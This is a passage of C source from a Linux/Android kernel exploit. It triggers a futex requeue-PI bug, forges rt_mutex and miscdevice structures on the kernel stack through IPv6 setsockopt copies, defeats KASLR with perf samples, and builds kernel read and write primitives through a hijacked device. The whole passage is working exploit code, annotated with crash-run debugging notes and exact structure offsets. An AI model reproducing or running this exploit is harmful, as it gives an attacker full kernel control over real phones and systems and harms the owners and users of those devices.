  }
  if ((A & 7) != 0 || (R & 7) != 0 || (T & 7) != 0 || (F & 7) != 0) {
    fprintf(stderr, "[geo] layout not 8-aligned — ABORT\n");
    geo_ok = 0;
  }
  if (R != F + MISCDEV_OFF_LIST || B != F || T != W + 0x50) {
    fprintf(stderr, "[geo] R!=F+0x18 or B!=F or T!=W+0x50 — ABORT\n");
    geo_ok = 0;
  }
  /* every bridge-critical greqs slot must be inside the 264B copy */
  if (G4_R_GREQS + 0x18 > X70_GREQS_BYTES ||
      G4_FOPS_GREQS + 0x68 > X70_GREQS_BYTES ||
      G4_FORGE_GREQS + 0x64 > X70_GREQS_BYTES ||
      GREQS_TO_RT_PRIO + 8 > X70_GREQS_BYTES) {
    fprintf(stderr, "[geo] MAPPING BUG: slots outside 264B copy — ABORT\n");
    geo_ok = 0;
  }
  /* v2.0 slot-agreement audit (run-6 pstore + §13.23 v2.0 derivation);
   * v2.9 T relocation (run-14 double-polluter verdict) noted per slot:
   *   W+0x30 (F+0x00==B+0x00)  minor|0xFFFFFFFF00000000 dual-use count —
   *                           persist (q-domain, walk never touches)
   *   W+0x38 (F+0x08)         name — persist (unused by misc_open)
   *   W+0x40 (F+0x10==B+0x10) fops==page==T dual-use — persist
   *   W+0x48 (F+0x18==R)      list.next — erase WRITES A-8 (persist);
   *                           stage-2 must re-stamp A-8 to keep the chain
   *   W+0x50 (T+0x00==B+0x20) T.owner == mutex owner — v2.9: mutex
   *                           fastpath writes current then 0 here;
   *                           try_module_get long done at open; stamp 0
   *   W+0x58 (T+0x08)         T.llseek == mutex wait_lock — fastpath
   *                           never touches; stamp 0
   *   W+0x60 (T+0x10)         T.read == mutex osq — fastpath never
   *                           touches; fn stamp (clean zone, run-14 4/4)
   *   W+0x68 (T+0x18)         T.write == mutex wait_list.next — fastpath
   *                           never touches; fn stamp (clean zone)
   *   W+0x70/0x78             T.read_iter/T.write_iter (prev T.read/
   *                           T.write) — only read when read/write==NULL;
   *                           run-14: 0x70 clean 4/4, 0x7A-0x7B = W2
   *                           read-path hook writes — never consumed
   *   W+0x80 (B+0x50)         needs_read_fill int — persist, stamp 0
   *   W+0x84 (B+0x54)         byte84 write gate — persist, stamp 0
   *   W+0x88 (B+0x58)         bin_buffer — persist, stamp W+0x90
   *   W+0x90 (B+0x60)         binsize int — WALK CLEARS to 0 after erase;
   *                           stage-2 re-stamps -1 AFTER the walk (order:
   *                           putd(BINSIZE) BEFORE the waiter-residue
   *                           writes); W2 read-path hits 0x94 hi dword
   *                           (binsize is the LOW int — unaffected)
   *   W+0x98/0xA0             waiter rb_right==R stamp / rb_left 0;
   *                           v2.9: == T.ioctl/T.compat — never called by
   *                           us; stage-2 zeroes 0x98 (ioctl hygiene)
   *   W+0xA8/0xB0/0xB8        waiter pi_tree self-ref stamps (persist);
   *                           v2.9: == T.mmap/T.open/T.release — stage-2
   *                           zeroes ALL THREE (open NULL -> misc_open
   *                           skips; release 0 -> close safe)
   *   W+0xC0                  waiter task slot — walk clears 0; v2.9: NOT
   *                           a T slot anymore (T ends at release+0x68=
   *                           W+0xB8); unconsumed by anything we do
   *   W+0xC8                  waiter->lock fake_lock STAMP PERSISTS;
   *                           v2.9: NOT T.release anymore; stage-2 still
   *                           zeroes it for hygiene
   *   W+0xD0                  waiter->prio — walk writes 120 */
  if (G4_FORGE_GREQS + G4_B_OFF_MUTEX != 0x50 ||
      G4_FORGE_GREQS + G4_B_OFF_NRF != 0x80 ||
      G4_FORGE_GREQS + G4_B_OFF_BYTE84 != 0x84 ||
      G4_FORGE_GREQS + G4_B_OFF_BINBUF != 0x88 ||
      G4_FORGE_GREQS + G4_B_OFF_BINSIZE != 0x90 ||
      G4_FOPS_GREQS + G4_T_OFF_READ != 0x60 ||
      G4_FOPS_GREQS + G4_T_OFF_WRITE != 0x68 ||
      G4_FOPS_GREQS + G4_T_OFF_OPEN != 0xB0 ||
      G4_FOPS_GREQS + G4_T_OFF_RELEASE != 0xB8) {
    fprintf(stderr, "[geo] layout slot-table mismatch\n");
    geo_ok = 0;
  }
  fprintf(stderr,
          "[geo] base=%#llx S0=%#llx slide=%#llx W=%#llx\n"
          "[geo] A=%#llx waiter=%#llx fake_lock=%#llx R=%#llx\n"
          "[geo] F=%#llx T=%#llx B=%#llx minor=%u\n",
          (unsigned long long)base, (unsigned long long)S0,
          (unsigned long long)g_slide, (unsigned long long)W,
          (unsigned long long)A, (unsigned long long)waiter,
          (unsigned long long)fake_lock, (unsigned long long)R,
          (unsigned long long)F, (unsigned long long)T,
          (unsigned long long)B, g_forge_minor);
  if (!geo_ok) {
    atomic_store(&g_geo_ok, 0);
    atomic_store(&g_stamp_done, 2);
    return NULL;
  }
  atomic_store(&g_geo_ok, 1);
  g_W = W; g_R = R; g_T = T; g_F = F; g_B = B;

  /* 3. build greqs 264B — v2.0 TWO-STAGE §13.23 layout (T=W+0x60,
   * F=B=W+0x30, R=W+0x48; identical buffer for both stamps — only the
   * q-domain tail differs, see stage-2 edits below) */
  unsigned char greqs[X70_GREQS_BYTES];
  memset(greqs, 0, sizeof(greqs));
  /* fake rt_mutex at window head (walk consume, G3-proven shape) */
  putq(greqs, X70_FAKE_LOCK_GREQS + 0x00, 0);      /* wait_lock */
  putq(greqs, X70_FAKE_LOCK_GREQS + 0x08, 0);      /* rb_root = 0 (empty-tree
                                    * reinsert path; erase parent!=NULL) */
  putq(greqs, X70_FAKE_LOCK_GREQS + 0x10, waiter); /* rb_leftmost */
  putq(greqs, X70_FAKE_LOCK_GREQS + 0x18, 0);      /* owner */
  /* forge miscdevice F == fake configfs buffer B == W+0x30.
   * Dual-use slots (single qword serves two roles):
   *   F+0x00 == B+0x00 : minor(u32) | 0xFFFFFFFF<<32 — misc walk reads
   *                      low32; configfs text-read reads the whole qword
   *                      as count (huge).
   *   F+0x10 == B+0x10 : fops == page == T — misc_open reads it as the
   *                      fops pointer (T); text-read reads it as the
   *                      source page (read aim base = T).
   * F+0x18 == R (W+0x48): erase writes head.next = R here; misc walk
   *                      starts at v5=R, matches minor on the first hop.
   * B+0x20 (W+0x50) == mutex owner: 0 (persist — walk never touches
   *                      W+0x50; unlocked mutex) */
  /* v2.11 (run-16 root cause A): ONE full-qword store — the old
   * putd(minor)+putq(F+0x04, 0xFFFFFFFF00000000) pair left W+0x34=0
   * and W+0x38(name)=0xFFFFFFFF, so the configfs text-read size was
   * 0x7B (verify slots pos<0x7B passed by luck; the first far kread
   * hit EOF -> ret=0 forever). Full qword = huge read window. */
  putq(greqs, G4_FORGE_GREQS + MISCDEV_OFF_MINOR,
        0xFFFFFFFF00000000ULL | (uint64_t)g_forge_minor);
  putq(greqs, G4_FORGE_GREQS + MISCDEV_OFF_FOPS, T);        /* == page */
  /* F+0x18 == R: leave 0 in the stamp — the erase writes A-8 here */
  /* fake fops T = W+0x50 (v2.9 relocation — slots overlap the B mutex
   * domain but 4.14's fastpath touches ONLY owner@T+0; every T slot
   * below is outside both the observed read-path W2 write set and the
   * mutex fastpath writes) */
  putq(greqs, G4_FOPS_GREQS + G4_T_OFF_OWNER, 0);   /* try_module_get(0)->1
                                    * (== B mutex owner; fastpath writes 0
                                    * back, try_module_get long done) */
  putq(greqs, G4_FOPS_GREQS + G4_T_OFF_LLSEEK, 0);  /* pread/pwrite skip
                                    * (== mutex wait_lock; never taken) */
  putq(greqs, G4_FOPS_GREQS + G4_T_OFF_READ,
        X70_CONFIGFS_READ_FILE + g_slide);          /* W+0x60 (mutex osq) —
                                    * run-14 clean zone, 4/4 victim ops */
  putq(greqs, G4_FOPS_GREQS + G4_T_OFF_WRITE,
        X70_CONFIGFS_WRITE_FILE + g_slide);         /* W+0x68 (mutex
                                    * wait_list.next) — clean zone */
  putq(greqs, G4_FOPS_GREQS + G4_T_OFF_OPEN, 0);    /* W+0xB0 (prev pi_tree
                                    * stamp slot): stage-2 zeroes; open
                                    * NULL -> misc_open skips */
  putq(greqs, G4_FOPS_GREQS + G4_T_OFF_RELEASE, 0); /* W+0xB8 (prev pi_tree
                                    * stamp slot): stage-2 zeroes; release
                                    * 0 -> close(bfd) safe */
  /* fake configfs buffer B == F == W+0x30 — remaining B slots:
   *   B+0x50 -> W+0x80 needs_read_fill int  = 0 (persist, gate open)
   *   B+0x54 -> W+0x84 byte84               = 0 (persist, write gate open)
   *   B+0x58 -> W+0x88 bin_buffer           = W+0x90 (write aim origin)
   * ORDERING: B+0x60 (binsize int, lands W+0x90) is written by the
   * waiter-residue block BELOW via putq(GREQS_TO_RT_BASE) — the -1 must
   * be filled in AFTER that block, or the waiter writes clobber it.
   * (In stage-1 it does not matter: post-walk W+0x90 = 0 either way; in
   * stage-2 the final value must be -1, so apply the patch after.) */
  putd(greqs, G4_FORGE_GREQS + G4_B_OFF_NRF, 0);
  putd(greqs, G4_FORGE_GREQS + G4_B_OFF_BYTE84, 0);
  putq(greqs, G4_FORGE_GREQS + G4_B_OFF_BINBUF, W + 0x90);
  /* waiter residue (G3-proven walk-consume shape) */
  putq(greqs, GREQS_TO_RT_BASE, A - 8);            /* parent_color = A-8 */
  putq(greqs, GREQS_TO_RT_RIGHT, R);               /* rb_right = R */
  putq(greqs, GREQS_TO_RT_LEFT, 0);                /* rb_left = 0 (leaf) */
  putq(greqs, GREQS_TO_RT_PITREE + 0x00, waiter + 0x18); /* pi_tree self */
  putq(greqs, GREQS_TO_RT_PITREE + 0x08, waiter + 0x18);
  putq(greqs, GREQS_TO_RT_PITREE + 0x10, waiter + 0x18);
  putq(greqs, GREQS_TO_RT_TASK, 0);                /* task = 0 */
  putq(greqs, GREQS_TO_RT_LOCK, fake_lock);        /* lock — walk gate 1 */
  putq(greqs, GREQS_TO_RT_PRIO, X70_STAMP_PRIO);   /* prio 130 != 120 */

  /* stage-1 greqs is ready — snapshot it for the restage (park loop) */
  unsigned char greqs1[X70_GREQS_BYTES];
  memcpy(greqs1, greqs, sizeof(greqs1));

  /* stage-2 patch (restage buffer): applied on top of greqs1 BEFORE the
   * second setsockopt.
   *   W+0x48 (F+0x18 == R): erase has written A-8 here; re-stamp A-8 so
   *     the 264B copy keeps the chain self-consistent mid-copy.
   *   W+0x90 (B+0x60 binsize): post-walk 0 — int -1 reopens the write
   *     capacity gate (erases the walk-written parent_color residue).
   *   W+0x98/0xA8/0xB0/0xB8 (+0xA0 via rb_left stamp): hygiene zeroes —
   *     walk-residue slots; v2.9: these are T.ioctl/compat/mmap/open/
   *     release — ioctl/mmap red line stands, open=NULL lets misc_open
   *     skip, release=0 makes close(bfd) safe (post-walk residue at
   *     0xA8/B0/B8 = pi_tree self-refs, MUST be zeroed).
   *   W+0xC8: post-walk fake_lock residue — v2.9: no longer a T slot;
   *     nothing reads it; left as-is (stage-2 does NOT zero it). */
  unsigned char greqs2[X70_GREQS_BYTES];
  memcpy(greqs2, greqs1, sizeof(greqs2));
  putq(greqs2, G4_R_GREQS, A - 8);            /* keep chain (list.next) */
  {
    unsigned char *pp = greqs2 + G4_FORGE_GREQS + G4_B_OFF_BINSIZE;
    uint32_t neg1 = 0xFFFFFFFFu;
    memcpy(pp, &neg1, 4);                     /* W+0x90 int = -1 */
  }
  putq(greqs2, 0x98, 0);                      /* waiter rb_right residue —
                                    * v2.9: == T.ioctl; hygiene zero */
  putq(greqs2, 0xA8, 0);                      /* waiter pi_tree stamps —
                                    * v2.9: == T.mmap; never called, zero
                                    * is the only safe fops value */
  putq(greqs2, 0xB0, 0);                      /* == T.open: misc_open
                                    * skips on NULL */
  putq(greqs2, 0xB8, 0);
  putq(greqs2, G4_FOPS_GREQS + G4_T_OFF_RELEASE, 0); /* release=W+0xB8=0
                                    * (dup of the line above; else
                                    * close(bfd) IABTs — run-6/run-14) */
  putq(greqs2, GREQS_TO_RT_PRIO, 0);          /* W+0xD0 hygiene */

  fprintf(stderr, "[stamp] stage-1 table (walk-valid + bridge-minimal):\n");
  dump_greqs(greqs, S0);
  fprintf(stderr, "[stamp] stage-2 table (restage: binsz=-1, chain A-8, "
                  "release=0):\n");
  dump_greqs(greqs2, S0);

  /* interlock: if main already gave up (g_done set), do NOT stamp —
   * a stamped-but-unconsumed-for hijack with no healer is the run-4
   * reboot recipe (pstore 19305). */
  if (atomic_load(&g_done)) {
    fprintf(stderr, "[victim] g_done already set, skip stamp\n");
    atomic_store(&g_stamp_done, 2);
    return NULL;
  }

  /* v2.4 (run-6..10 five-run forensic reconstruction): EVERY kernel entry
   * on this thread's stack after the stamp#1 copy can overwrite the window.
   * run-6 (v1) created its helper socket BEFORE the stamp and the window
   * (read/write fns included) survived all the way into misc_open — pstore
   * proved it (W+0x60/0x68 = configfs fns, W+0x38 = A-8, x24 = T).
   * v2.0..v2.3 moved fd2 (and later the 64-socket pool) creation to AFTER
   * stamp#1 / before park: those socket() syscalls descend the same stack
   * through the window region and wreck the fake lock/tree slots BEFORE
   * the consume — the walk gate then fails silently, misc_list never gets
   * hijacked, the bridge open returns the REAL device fops and every
   * pread/pwrite hits the real driver (ion EINVAL / mali0 EPERM). This
   * single regression explains run-7 (impure branch was a second-order
   * variant), run-8/9 (fd2 after stamp) and run-10b (pool after stamp).
   * FIX: restore the v1 ordering — stamp socket AND the whole restage pool
   * are created HERE, before stamp#1; after the stamp copy this thread
   * performs ZERO syscalls until park exit. */
  int fd = socket(AF_INET6, SOCK_DGRAM, 0);
  if (fd < 0) {
    atomic_store(&g_stamp_done, 2);
    return NULL;
  }
  g_restage_pool_ok = 0;
  for (int i = 0; i < G4_RESTAGE_POOL; i++) {
    g_restage_fds[i] = socket(AF_INET6, SOCK_DGRAM, 0);
    if (g_restage_fds[i] < 0) {
      fprintf(stderr, "[restage] pool socket %d errno=%d (pool shrinks)\n",
              i, errno);
      break;
    }
    g_restage_pool_ok++;
  }
  fprintf(stderr, "[restage] pool ready PRE-STAMP (%d sockets) — v2.4 "
                  "ordering restored (run-6 lesson)\n", g_restage_pool_ok);
  g_restage_fd_next = 0;

  /* 4. stamp #1 (stage-1 table) — flag first, park with zero syscalls
   * (run-1 ordering). v2.4: fd and the restage pool are ALREADY created
   * above (pre-stamp, v1 ordering) — nothing between this copy and the
   * park loop may enter the kernel. */
  errno = 0;
  int rc = setsockopt(fd, IPPROTO_IPV6, MCAST_JOIN_SOURCE_GROUP,
                      greqs, X70_GREQS_BYTES);
  int serr = errno;
  int sfd = fd;
  if (rc == -1 && serr == 99)
    atomic_store(&g_stamp_done, 1);
  else {
    atomic_store(&g_stamp_done, 2);
    close(sfd);
    return NULL;
  }

  /* 5. v2.8 SERVICE LOOP — the victim owns ONLY the window-dependent ops.
   *
   * POLLUTER (run-12c..12f pstore verdict): after the consume this thread
   * is SCHED_NORMAL and busy-spins, so CFS switches it out every period;
   * schedule()/__schedule()/context_switch frames descend 0x2A0+ past S0
   * and rewrite the window (two polluted slots normalize to schedule+0x70,
   * IDA-proven). v2.3..v2.6 tried to win the race from the MAIN side and
   * lost every time — the restage handshake published done=1 only AFTER
   * setsockopt returned, so preemption at the return point wrecked the
   * window before main ever saw done.
   *
   * v2.7 tried "every op victim-side" and run-13 pstore refuted it for
   * open/close: the OPEN chain's own frames (path_openat 0x143c etc.)
   * descend the CALLER's stack sp=S0-0x3F0 — on THIS stack that swept the
   * entire window band [408..672] (crash: misc_open+0x48 read a
   * half-clobbered R slot, x22=0x28a80a858 = R's low32 with a wrecked
   * high dword). IDA full-chain audit (ef97b55c): open chain 0x3F0,
   * close/fput 0x360 — both IMPOSSIBLE here; pread/pwrite chains 0x150
   * (336) — BELOW the window top 408, zero contact, safe here.
   *
   * v2.8 loop body = sched_yield() -> restage -> op(pread/pwrite) ->
   * publish. The yield runs FIRST because setsockopt's EL0 return point
   * is a preemption trigger: with need_resched pending from the idle
   * spin, schedule() could fire INSIDE that return — wrecking the window
   * AFTER the copy but BEFORE the op reads it (the v2.7 hidden flaw,
   * same POLLUTER mechanism). yield pays the debt + grants a fresh
   * timeslice, and the body then contains no further preemption hazard
   * we control. sys_sched_yield is pi-tail-free (IDA: spinlock/rq
   * flags/yield_task/plug-flush only — no rt_mutex walk#2 risk).
   *
   * Idle-window rot between requests is FINE — the next request's own
   * restage repairs the window before its op. */
  uint64_t t0 = mono_ns();
  int served = 0;
  for (;;) {
    if (atomic_load(&g_done))
      break;
    int op = atomic_load(&g_svc_req);
    if (op) {
      /* --- yield FIRST: clear the preemption debt before the copy
       * (v2.8 fix for the EL0-return trap; see block comment above) --- */
      sched_yield();
      /* --- restage: fresh stage-2 copy lands at W (same syscall shape,
       * same thread, same frame chain; the -99 return never consumes).
       * Pool: fresh sockets first; once exhausted wrap round-robin (the
       * 264B copy_from_user runs at do_ipv6_setsockopt entry before any
       * group validation, so a reused socket copies at the same depth;
       * run-10b died on EXHAUSTION, not reuse). --- */
      int fdn;
      if (g_restage_fd_next < g_restage_pool_ok)
        fdn = g_restage_fds[g_restage_fd_next++];
      else if (g_restage_pool_ok > 0)
        fdn = g_restage_fds[g_restage_fd_next++ % g_restage_pool_ok];
      else
        fdn = -1;
      int rstage = 0;                       /* 1 = -1/99 ok */
      if (fdn < 0) {
        rstage = -1;                        /* pool empty (no sockets) */
      } else {
        errno = 0;
        int rc2 = setsockopt(fdn, IPPROTO_IPV6, MCAST_JOIN_SOURCE_GROUP,
                             greqs2, X70_GREQS_BYTES);
        int serr2 = errno;
        rstage = (rc2 == -1 && serr2 == 99) ? 1 : 2;
      }
      /* --- op, IMMEDIATELY after the copy — the ONLY syscalls between
       * the stage-2 copy and the bridge op are none; pread/pwrite chains
       * are 336-deep (above the window top, zero window contact) --- */
      int rop = 0, rop_errno = 0;
      int64_t pos = ((int64_t)(uint32_t)atomic_load(&g_svc_pos_hi) << 32) |
                    (uint32_t)atomic_load(&g_svc_pos_lo);
      int len = atomic_load(&g_svc_len);
      switch (op) {
      case SVC_RESTM:
        rop = 0;                            /* stage-only handshake — main
                                             * follows up with ITS open */
        break;
      case SVC_READ:
        errno = 0;
        rop = (int)pread64(g_svc_br_fd, g_svc_buf,
                           (size_t)(len > 16 ? 16 : len), pos);
        rop_errno = errno;
        break;
      case SVC_WRITE:
        errno = 0;
        rop = (int)pwrite64(g_svc_br_fd, g_svc_buf,
                            (size_t)(len > 16 ? 16 : len), pos);
        rop_errno = errno;
        break;
      default:
        rop = -1;
        rop_errno = 22;
        break;
      }
      /* --- publish, then disarm --- */
      atomic_store(&g_svc_restage, rstage);
      atomic_store(&g_svc_errno, rop_errno);
      atomic_store(&g_svc_res, rop);
      atomic_store(&g_svc_req, 0);
      served++;
      atomic_store(&g_svc_served, served);
      t0 = mono_ns();          /* restart the park budget */
      continue;
    }
    /* v2.1 (run-7 lesson): bounded park fuse; g_done is set by ctrl AFTER
     * the release-slot sentinel so the window stays frozen until every op
     * is done. */
    if (mono_ns() - t0 > 600000000000ull) {
      atomic_store(&g_park_to, 1);
      break;
    }
  }

  /* v2.3: close the whole restage pool (single post-park batch — pool
   * fds were consumed by setsockopt but never closed inside the loop to
   * keep the branch pure). v2.8: the bridge fd (g_svc_br_fd) is NOT
   * closed here — it is main's fd (opened by main after a SVC_RESTM
   * stage; main's sentinel re-verifies the release slot 0 before
   * close(bfd)); fd table is process-shared so main's close is the
   * single, controlled fput. */
  for (int i = 0; i < g_restage_pool_ok; i++)
    close(g_restage_fds[i]);
  fprintf(stderr, "[restage] pool closed (%d), used=%d (fresh=%d), svc "
                  "ops=%d\n",
          g_restage_pool_ok, g_restage_fd_next,
          g_restage_fd_next > g_restage_pool_ok ? g_restage_pool_ok
                                                : g_restage_fd_next,
          served);
  fprintf(stderr, "[t=%llums][stamp] setsockopt rc=%d errno=%d (expect -1/99) "
                  "bridge fd=%d\n",
          (unsigned long long)(mono_ns() / 1000000ull),
          rc, serr, g_svc_br_fd);
  close(sfd);
  fprintf(stderr, "[victim] park exit done=%d timeout=%d\n",
          atomic_load(&g_done), atomic_load(&g_park_to));
  return NULL;
}

static void *owner_thread(void *unused) {
  (void)unused;
  if (futex_op(&f_pi_target, OP_PRIV(FUTEX_LOCK_PI), 0, NULL, NULL, 0) != 0)
    fprintf(stderr, "[owner] LOCK_PI(target) errno=%d\n", errno);
  while (!atomic_load(&waiter_ready)) { usleep(1000); }
  atomic_store(&owner_armed, 1);
  errno = 0;
  long ret = futex_op(&f_pi_chain, OP_PRIV(FUTEX_LOCK_PI), 0, NULL, NULL, 0);
  fprintf(stderr, "[owner] LOCK_PI(chain) ret=%ld errno=%d\n", ret, errno);
  atomic_store(&owner_chain_done, ret == 0 ? 1 : -1);
  for (;;) sleep(1);
}

static int ghostlock_trigger(void) {
  while (!atomic_load(&waiter_waiting) || !atomic_load(&owner_armed))
    usleep(1000);
  usleep(250000);

  long ret = -1; int eno = 0; int hit = 0;
  for (int t = 1; t <= 32; t++) {
    errno = 0;
    ret = futex_op(&f_wait, OP_PRIV(FUTEX_CMP_REQUEUE_PI), 1, (void *)1,
                   &f_pi_target, 0);
    eno = errno;
    if (ret < 0 && eno == EDEADLK) {
      fprintf(stderr, "[route] GhostLock EDEADLK hit at try=%d\n", t);
      atomic_store(&requeue_complete, 1);
      hit = 1;
      futex_op(&f_wait, OP_PRIV(FUTEX_WAKE), 1, NULL, NULL, 0);
      break;
    }
    if (ret > 0) {
      fprintf(stderr, "[route] clean requeue ret=%ld — abort\n", ret);
      break;
    }
    if (ret == 0) { ret = -1; eno = EAGAIN; }
    if (eno != EAGAIN && eno != ETIMEDOUT) break;
    usleep(5000);
  }
  if (!hit) {
    fprintf(stderr, "[route] failed ret=%ld errno=%d — no stamp\n", ret, eno);
    atomic_store(&requeue_complete, -1);
    f_wait = 1;
    futex_op(&f_wait, OP_PRIV(FUTEX_WAKE), 1, NULL, NULL, 0);
  }
  return hit;
}

/* ---------- KASLR probe (main thread) ---------- */
static int perf_kaslr_probe(void) {
  struct perf_event_attr a;
  memset(&a, 0, sizeof(a));
  a.size = sizeof(a);
  a.type = PERF_TYPE_SOFTWARE;
  a.config = PERF_COUNT_SW_CPU_CLOCK;
  a.sample_period = 1000;
  a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_TID;
  a.exclude_kernel = 0;
  a.watermark = 1;
  a.wakeup_watermark = 1;

  errno = 0;
  int fd = (int)perf_open(&a, 0, -1, -1, 0);
  if (fd < 0) {
    fprintf(stderr, "[perf] open errno=%d — stop\n", errno);
    return -1;
  }
  size_t pgsz = (size_t)sysconf(_SC_PAGESIZE);
  void *ring = mmap(NULL, 3 * pgsz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
  if (ring == MAP_FAILED) { close(fd); return -1; }
  volatile struct perf_event_mmap_page *mp = ring;
  uint64_t min_ip = ~0ULL; int samples = 0;
  static _Atomic uint64_t last;
  for (int i = 0; i < 400 && samples < 64; i++) {
    struct timespec t = {0, 400000};
    nanosleep(&t, NULL);
    __sync_synchronize();
    uint64_t head = mp->data_head;
    __sync_synchronize();
    uint64_t tail = atomic_load(&last);
    unsigned char *base = (unsigned char *)ring + pgsz;
    uint64_t mask = 2 * pgsz - 1;
    while (tail != head) {
      uint64_t off = tail & mask;
      struct { uint32_t type; uint16_t misc; uint16_t size; } h;
      memcpy(&h, base + off, sizeof(h));
      if (off + h.size > 2 * pgsz) break;
      if (h.type == PERF_RECORD_SAMPLE) {
        uint64_t ip;
        memcpy(&ip, base + off + 8, 8);
        if ((ip >> 48) == 0xFFFF) {
          if (ip < min_ip) min_ip = ip;
          samples++;
        }
      }
      tail += h.size;
    }
    atomic_store(&last, tail);
  }
  munmap(ring, 3 * pgsz);
  close(fd);
  if (!samples) { fprintf(stderr, "[perf] no kernel samples — stop\n"); return -1; }
  uint64_t block = min_ip & ~0x1FFFFFULL;
  uint64_t slide = block + 0x80000 - KIMAGE_TEXT_BASE_STATIC;
  fprintf(stderr, "[perf] samples=%d min_ip=%#llx slide=%#llx\n", samples,
          (unsigned long long)min_ip, (unsigned long long)slide);
  if (slide & 0x1FFFFF) { fprintf(stderr, "[perf] slide not 2MB-aligned — stop\n"); return -1; }
  g_slide = slide;
  return 0;
}

/* ---------- bridge primitives (controller, post-consume+restage) ----------
 * fake configfs buffer B == F == W+0x30 (v2.0):
 *   text read:  source = *(B+0x10) = T = W+0x60, count = *(B+0) qword =
 *               minor | 0xFFFFFFFF<<32 (huge). pread pos = target-(W+0x60).
 *   bin write:  dest  = *(B+0x58) = W+0x90, size int = -1 (stage-2).
 *               pwrite pos = target-(W+0x90).
 * simple_*_buffer gates: pos bit63 set -> -22 (both abort on negative
 * pos — all real targets lie far above the window; run-6 dump: W in
 * 0xffffff8031af.... vmalloc, image targets in 0xffffff96c5e0....
 * => every pos positive by construction; the runtime guard stays as a
 * tripwire). */
/* v2.8 service client: issue one op to the victim and wait. The victim
 * performs sched_yield() -> restage(setsockopt stage-2) -> op
 * (pread/pwrite only) in one loop-body pass on its own thread; the only
 * scheduling point is the deliberate leading yield. Every attempt is
 * therefore a fresh window + op; a bad op result just triggers another
 * request (another fresh yield+restage+op).
 *
 * Handshake (seq_cst atomics): main latches pos/len/buf/op THEN arms
 * g_svc_req; victim latches the opcode, yields, restages, ops, publishes
 * res/errno/restage, clears g_svc_req; main spins on g_svc_req==0.
 * Returns 0 ok, -1 timeout, -2 restage anomaly (request consumed). */
static int svc_request(int opcode, int64_t pos, int len,
                       const void *wbuf, int *res, int *op_errno,
                       uint32_t budget_ms) {
  uint64_t t0 = mono_ns();
  while (atomic_load(&g_svc_req)) {
    if (mono_ns() - t0 > (uint64_t)budget_ms * 1000000ull) return -1;
    __asm volatile("yield");
  }
  if (wbuf && len > 0)
    memcpy(g_svc_buf, wbuf, (size_t)(len > 16 ? 16 : len));
  atomic_store(&g_svc_res, 0);
  atomic_store(&g_svc_errno, 0);
  atomic_store(&g_svc_restage, 0);
  atomic_store(&g_svc_pos_lo, (int)(uint32_t)(pos & 0xFFFFFFFF));
  atomic_store(&g_svc_pos_hi, (int)(uint32_t)((uint64_t)pos >> 32));
  atomic_store(&g_svc_len, len);
  atomic_store(&g_svc_req, opcode);
  atomic_fetch_add(&g_restage_reqs, 1);
  t0 = mono_ns();
  while (atomic_load(&g_svc_req)) {
    if (mono_ns() - t0 > (uint64_t)budget_ms * 1000000ull) return -1;
    __asm volatile("yield");
  }
  int rstage = atomic_load(&g_svc_restage);
  if (rstage != 1) {
    atomic_fetch_add(&g_restage_fails, 1);
    fprintf(stderr, "[svc] restage=%d (pool/errno anomaly) — result "
                    "ignored, retry\n", rstage);
    return -2;
  }
  if (res) *res = atomic_load(&g_svc_res);
  if (op_errno) *op_errno = atomic_load(&g_svc_errno);
  return 0;
}

/* v2.8 bridge open — MAIN-side syscall (run-13 verdict). The OPEN chain's
 * own frames (path_openat 0x143c etc.) descend the CALLER's stack 0x3F0
 * deep: on the victim that swept the whole window band (run-13 crash);
 * on MAIN it is harmless — the window lives on the VICTIM's stack, and
 * misc_open reads the forge (kernel addresses at W) cross-stack, as
 * run-11/12c/12d/12f proved four times over (their crashes were the
 * schedule() wrecker between the copy and the open — closed here by the
 * victim's yield-first stage + immediate main open). Each attempt:
 * victim SVC_RESTM (yield -> stage-2 copy lands W -> publish), then main
 * opens IMMEDIATELY — the stage-to-open gap is a spin-observe plus the
 * open path (µs), far below the CFS tick. A benign open failure (fd<0)
 * retries with another fresh stage; a wrecked-window failure mode where
 * T.open reads garbage = IABT (unretryable, ~1e-3 accepted residual). */
static int svc_bridge_open(int *fd_out) {
  for (int attempt = 0; attempt < G4_OP_RETRY_MAX; attempt++) {
    int res = 0, op_errno = 0;
    int rc = svc_request(SVC_RESTM, 0, 0, NULL, &res, &op_errno,
                         G4_OP_RETRY_BUDGET_MS);
    if (rc == -1) {
      fprintf(stderr, "[svc] open stage handshake timeout at attempt %d "
                      "— STOP\n", attempt);
      return -1;
    }
    if (rc == -2)
      continue;               /* restage anomaly — fresh stage + retry */
    errno = 0;
    int fd = open(g_bridge_node, O_RDWR);   /* MAIN stack — window safe */
    int en = errno;
    if (fd >= 0) {
      if (attempt)
        fprintf(stderr, "[svc] open recovered at attempt %d\n", attempt);
      *fd_out = fd;
      g_svc_br_fd = fd;       /* victim's pread/pwrite use this fd number
                               * (process-shared fd table) */
      return 0;
    }
    if (attempt < 4 || attempt == G4_OP_RETRY_MAX - 1)
      fprintf(stderr, "[svc] open attempt %d ret=%d errno=%d — retry "
                      "(each attempt = fresh stage + main open)\n",
              attempt, fd, en);
  }
  fprintf(stderr, "[svc] open EXHAUSTED %d attempts — STOP\n",
          G4_OP_RETRY_MAX);
  return -1;
}

/* v2.8 kread/kwrite: every attempt is a victim-side
 * yield+restage+pread/pwrite (pread/pwrite chains are 336-deep, below
 * the 408 window top — the victim stack never touches the window).
 * Failures (restage landed, op executed, but result mismatched) mean
 * either the fd is not ours (real fops -> EINVAL, run-9/10b shape) or
 * the fd number went stale; both simply trigger another fresh
 * yield+restage+op. */
/* v2.21b-r2 GUARD (crash #16 root cause, run-28): the band-guard design
 * was WRONG both ways. The run-27 crash-#15 vector: sscanf-saturated
 * ULONG_MAX target -> pos = ULONG_MAX-(W+0x50) ~= 511GiB POSITIVE —
 * inside BOTH the handoff spec's 512GiB band (0x8000000000) AND the
 * r1 "correction" (0x4000000000 = 256GiB) which additionally BLOCKED
 * this boot's legitimate heal node (miscdevice on the linear-map heap
 * 0xffffffc3e58df550, pos ~= 273GiB) -> heal abort -> bridge_fail ->
 * safe_stop close() of the still-forged bridge fd -> deferred fput
 * task_work BLR'd the schedule-polluted flush slot (W+0xB8 user ptr
 * 0x621d59d61c, pstore 8600000f) = crash #16. THE FIX: not a pos band
 * at all — a two-sided TARGET window. Legitimate kernel targets live
 * in [vmalloc 0xffffff80-87..., linear-map heap up to 0xffffffe6/fe...]
